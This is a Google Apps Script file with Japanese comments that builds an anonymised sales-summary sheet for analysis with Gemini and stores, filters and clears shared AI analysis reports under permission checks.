// 個人が特定される情報（詳細・お客様名等）は出力しない。
// ============================================================================
const AI_SUMMARY_SHEET_NAME = 'AI分析用サマリ';

/**
 * 「AI分析用サマリ」シートを最新のデータで作り直す。スプレッドシートのメニューから実行する。
 */
// 末尾に_を付けて非公開にしている（画面のブラウザから直接呼び出されないようにするため。メニュー専用）
function buildAiAnalysisSheet_() {
  const ss = SpreadsheetApp.getActiveSpreadsheet();
  const shopList = getShopList_();
  const cutoff = getRetentionCutoffDate_();
  const periods = getRecentPeriods_();
  const periodKeys = {};
  periods.forEach(function (p) { periodKeys[p.key] = p.label; });

  // ---- 生データを読み込む（保存期間内のみ） ----
  const rows = [];
  shopList.forEach(function (shop) {
    const sheet = ss.getSheetByName(shop.name);
    if (!sheet) return;
    const lastRow = sheet.getLastRow();
    if (lastRow < 2) return;
    const values = sheet.getRange(2, 1, lastRow - 1, HEADERS_MAIN.length).getValues();
    values.forEach(function (r) {
      const targetDate = normalizeTargetDate_(r[4]);
      if (!targetDate || targetDate < cutoff) return;
      const info = getFiscalPeriodInfo_(targetDate);
      rows.push({
        shopName: shop.name,
        resale: r[0],
        sts: r[1],
        pax: Number(r[2]) || 0,
        month: String(r[3] || ''),
        reason: String(r[8] || '') || '(未設定)',
        city: String(r[9] || '') || '(未設定)',
        contact: String(r[13] || '') || '(未設定)',
        purpose: String(r[12] || '') || '(未設定)',
        periodLabel: info ? periodLabel_(info.periodNumber, info.half) : '(期不明)'
      });
    });
  });

  // ---- 集計ヘルパー（区分ごとに未成約数・リセール数・継続率などを積む） ----
  const buckets = {};
  const push = function (category, name, row) {
    const key = category + '｜' + name;
    if (!buckets[key]) {
      buckets[key] = { category: category, name: name, total: 0, resale: 0, progress: 0, lost: 0, contract: 0, pax: 0 };
    }
    const b = buckets[key];
    b.total += 1;
    if (row.resale === '〇') b.resale += 1;
    if (row.sts === 'リセール中') b.progress += 1;
    if (row.sts === '失注') b.lost += 1;
    if (row.sts === '成約') { b.contract += 1; b.pax += row.pax; }
  };

  rows.forEach(function (r) {
    push('全体', '全体', r);
    push('店舗別', r.shopName, r);
    push('未成約理由(大)別', r.reason, r);
    push('都市コード別', r.city, r);
    push('接客方法別', r.contact, r);
    push('旅行目的(小)別', r.purpose, r);
    push('期別', r.periodLabel, r);
    push('月別', (r.month.indexOf('0') === 0 ? r.month.substring(1) : r.month) + '月', r);
    push('店舗×期別', r.shopName + ' / ' + r.periodLabel, r);
  });

  // ---- シートへ書き出し ----
  let sheet = ss.getSheetByName(AI_SUMMARY_SHEET_NAME);
  if (sheet) {
    sheet.clear();
  } else {
    sheet = ss.insertSheet(AI_SUMMARY_SHEET_NAME);
  }

  const note = [
    ['このシートは「AI分析用サマリ」です（メニューから再作成できます）'],
    ['集計対象: 表示期間（' + periods.map(function (p) { return p.label; }).join('・') + '） / 基準日 ' + cutoff + ' 以降'],
    ['用語: 未成約=その場で成約に至らなかった相談 / リセール=再提案・フォローの実施'],
    ['リセール継続率 = リセール数 ÷ 未成約数（最重要指標） / リセール成約率 = 成約数 ÷ リセール数'],
    ['お客様個人が特定される情報は含めていません'],
    ['']
  ];
  sheet.getRange(1, 1, note.length, 1).setValues(note);
  sheet.getRange(1, 1).setFontWeight('bold');

  const header = ['区分', '名称', '未成約数', 'リセール数', 'リセール継続率%', 'リセール中', '失注', '成約数', 'PAX数', 'リセール成約率%'];
  const headerRow = note.length + 1;
  sheet.getRange(headerRow, 1, 1, header.length).setValues([header])
    .setFontWeight('bold').setBackground('#1d4ed8').setFontColor('#ffffff');

  const categoryOrder = ['全体', '期別', '店舗別', '店舗×期別', '未成約理由(大)別', '都市コード別', '接客方法別', '旅行目的(小)別', '月別'];
  const body = Object.keys(buckets).map(function (k) { return buckets[k]; });
  body.sort(function (a, b) {
    const ca = categoryOrder.indexOf(a.category), cb = categoryOrder.indexOf(b.category);
    if (ca !== cb) return ca - cb;
    return b.total - a.total;
  });

  const values = body.map(function (b) {
    return [
      b.category, b.name, b.total, b.resale,
      b.total > 0 ? Math.round((b.resale / b.total) * 1000) / 10 : 0,
      b.progress, b.lost, b.contract, b.pax,
      b.resale > 0 ? Math.round((b.contract / b.resale) * 1000) / 10 : 0
    ];
  });

  if (values.length > 0) {
    setValuesSafe_(sheet.getRange(headerRow + 1, 1, values.length, header.length), values);
  }
  sheet.setFrozenRows(headerRow);
  sheet.autoResizeColumns(1, header.length);

  return { success: true, rowCount: values.length, sourceRowCount: rows.length };
}

/**
 * メニューから実行したときに、完了メッセージをダイアログで知らせる。
 */
function buildAiAnalysisSheetFromMenu() {
  // メニューから開いたスプレッドシート上でしか動かない関数。ウェブ画面（google.script.run）からは
  // 呼び出せてしまうため、先に画面（UI）を取得して、スプレッドシートを開いていない呼び出しを弾く
  // （ウェブからの呼び出しでは getUi() が例外になり、何も書き込まれない）
  const ui = SpreadsheetApp.getUi();
  try {
    const res = withDataLock_(buildAiAnalysisSheet_);
    ui.alert(
      '「' + AI_SUMMARY_SHEET_NAME + '」シートを更新しました。\n\n' +
      '元データ ' + res.sourceRowCount + ' 件から ' + res.rowCount + ' 行の集計を作成しました。\n' +
      'このシートを開いた状態で、サイドパネルのGeminiに質問すると傾向分析ができます。\n\n' +
      '質問例：\n' +
      '・リセール継続率が低い店舗はどこ？全体平均と比べてどれくらい差がある？\n' +
      '・継続率が低い店舗で多い未成約理由は？\n' +
      '・期をまたいで継続率が落ちている店舗はある？'
    );
  } catch (err) {
    ui.alert('AI分析用サマリの作成に失敗しました:\n' + err.message);
  }
}

// ============================================================================
// AI分析レポート（Geminiの回答をダッシュボード上に保存・共有する）
// ----------------------------------------------------------------------------
// 外部APIを使わないため分析文の生成そのものはGemini側で行うが、その回答を
// この画面に貼り戻して保存しておくことで、全員が同じ所見をダッシュボード上で
// 見られるようにする。誰がいつ・どの範囲で分析したかも一緒に残す。
// ============================================================================
const AI_REPORT_SHEET_NAME = 'AI分析レポート';

/**
 * 「AI分析レポート」シートを取得する。無ければ作成する（初期化の再実行は不要）。
 */
function ensureAiReportSheet_() {
  const ss = SpreadsheetApp.getActiveSpreadsheet();
  let sheet = ss.getSheetByName(AI_REPORT_SHEET_NAME);
  if (!sheet) {
    sheet = ss.insertSheet(AI_REPORT_SHEET_NAME);
    const headers = ['保存日時', '作成者', '対象範囲', '本文'];
    sheet.getRange(1, 1, 1, headers.length).setValues([headers])
      .setFontWeight('bold').setBackground('#5b21b6').setFontColor('#ffffff');
    sheet.setFrozenRows(1);
    sheet.setColumnWidths(1, 3, 140);
    sheet.setColumnWidth(4, 700);
  }
  return sheet;
}

/**
 * Geminiの分析結果をダッシュボードへ保存する（マスタ管理権限のみ）。
 * 保存した内容は全員のダッシュボードに出る全社共有の掲示物にあたるため、
 * 閲覧範囲（canViewAllStores）ではなく管理権限（canManageMaster）で判定する。
 * @param {string} scopeLabel この分析がどの範囲を対象にしたか（例: 「全店舗 / 46期下期」）
 * @param {string} body Geminiが出力した分析文
 */
function saveAiReport(scopeLabel, body) {
  return lockedEndpoint_(function () { return saveAiReportImpl_(scopeLabel, body); });
}

/** saveAiReport の本体（同時実行制御は上の公開関数で行う。直接呼ばないこと） */
function saveAiReportImpl_(scopeLabel, body) {
  try {
    const ctx = getCurrentUserContext_();
    if (!ctx.canManageMaster) {
      throw new Error(permissionDeniedMessage_('分析レポートの保存', ctx));
    }
    body = String(body || '').trim();
    if (!body) {
      throw new Error('分析結果が空です。Geminiの回答を貼り付けてください。');
    }
    if (body.length > 20000) {
      throw new Error('分析結果が長すぎます（20,000文字以内にしてください）。');
    }

    const sheet = ensureAiReportSheet_();
    const savedAt = Utilities.formatDate(new Date(), Session.getScriptTimeZone(), 'yyyy-MM-dd HH:mm');
    const author = ctx.employeeName || ctx.email || '（未登録ユーザー）';
    // 新しいものが上に来るよう、ヘッダーの直下へ挿入する
    sheet.insertRowAfter(1);
    setValuesSafe_(sheet.getRange(2, 1, 1, 4), [[savedAt, author, String(scopeLabel || ''), body]]);
    sheet.getRange(2, 4).setWrap(true);

    return { success: true, report: { savedAt: savedAt, author: author, scope: String(scopeLabel || ''), body: body } };
  } catch (err) {
    return { success: false, error: errorForClient_(err) };
  }
}

/**
 * 分析レポートの対象範囲（「水戸コムボックス310・高崎オーパ / 全期間」形式）が、
 * 閲覧できる店舗（inScopeShopNames）だけを対象にしているかを判定する。
 * 自店舗・自エリアの権限の人に、範囲外の店舗の数字を含む文章を見せないための絞り込みに使う。
 */
function isReportWithinScope_(scope, inScopeShopNames) {
  const shopPart = String(scope || '').split('/')[0].trim();
  if (!shopPart || shopPart === '全店舗') return false;
  const shops = shopPart.split('・').map(function (x) { return x.trim(); }).filter(function (x) { return x; });
  return shops.length > 0 && shops.every(function (x) { return inScopeShopNames.indexOf(x) !== -1; });
}

/**
 * 保存済みの分析レポートを新しい順に返す。
 * 一般・管理者には「自分が閲覧できる範囲（自店舗／自エリア）の店舗だけを対象に作成されたレポート」
 * だけを返す。（範囲外の店舗を含むレポートは本文に他店舗の数字が含まれるため、
 *   閲覧範囲の権限設定に合わせて除外する）
 * @param {number} limit 取得件数（既定5件）
 */
function getAiReports(limit) {
  try {
    const ctx = getCurrentUserContext_();
    const ss = SpreadsheetApp.getActiveSpreadsheet();
    const sheet = ss.getSheetByName(AI_REPORT_SHEET_NAME);
    if (!sheet) return { success: true, reports: [], canSave: ctx.canManageMaster };

    const lastRow = sheet.getLastRow();
    if (lastRow < 2) return { success: true, reports: [], canSave: ctx.canManageMaster };

    const want = Math.max(1, parseInt(limit, 10) || 5);
    const inScopeShopNames = filterShopsByScope_(getShopList_(), ctx).map(function (s) { return s.name; });
    const values = sheet.getRange(2, 1, lastRow - 1, 4).getValues();
    const reports = values
      .filter(function (r) { return String(r[3] || '').trim() !== ''; })
      .filter(function (r) {
        if (ctx.scope === 'all') return true;
        return isReportWithinScope_(String(r[2] || ''), inScopeShopNames);
      })
      .slice(0, want)
      .map(function (r) {
        return {
          savedAt: serializeCellValue_(r[0]),
          author: String(r[1] || ''),
          scope: String(r[2] || ''),
          body: String(r[3] || '')
        };
      });
    return { success: true, reports: reports, canSave: ctx.canManageMaster };
  } catch (err) {
    return { success: false, error: errorForClient_(err) };
  }
}

/**
 * 保存済みの分析レポートを消す（マスタ管理権限のみ）。
 * 見出し行と「AI分析レポート」シート自体は残し、中身だけを空にする。
 * @param {boolean} latestOnly trueなら最新の1件だけ、falseなら全件を消す
 */
function clearAiReports(latestOnly) {
  return lockedEndpoint_(function () { return clearAiReportsImpl_(latestOnly); });
}

/** clearAiReports の本体（同時実行制御は上の公開関数で行う。直接呼ばないこと） */
function clearAiReportsImpl_(latestOnly) {
  try {
    const ctx = getCurrentUserContext_();
    if (!ctx.canManageMaster) {
      throw new Error(permissionDeniedMessage_('分析レポートの削除', ctx));
    }

    const ss = SpreadsheetApp.getActiveSpreadsheet();
    const sheet = ss.getSheetByName(AI_REPORT_SHEET_NAME);
    if (!sheet) return { success: true, clearedCount: 0 };

    const lastRow = sheet.getLastRow();
    if (lastRow < 2) return { success: true, clearedCount: 0 };

    if (latestOnly) {
      // 最新＝ヘッダーの直下（保存時に上へ挿入しているため）
      sheet.deleteRow(2);
      return { success: true, clearedCount: 1 };
    }

    const count = lastRow - 1;
    sheet.getRange(2, 1, count, 4).clearContent();
    return { success: true, clearedCount: count };
  } catch (err) {
    return { success: false, error: errorForClient_(err) };
  }
}
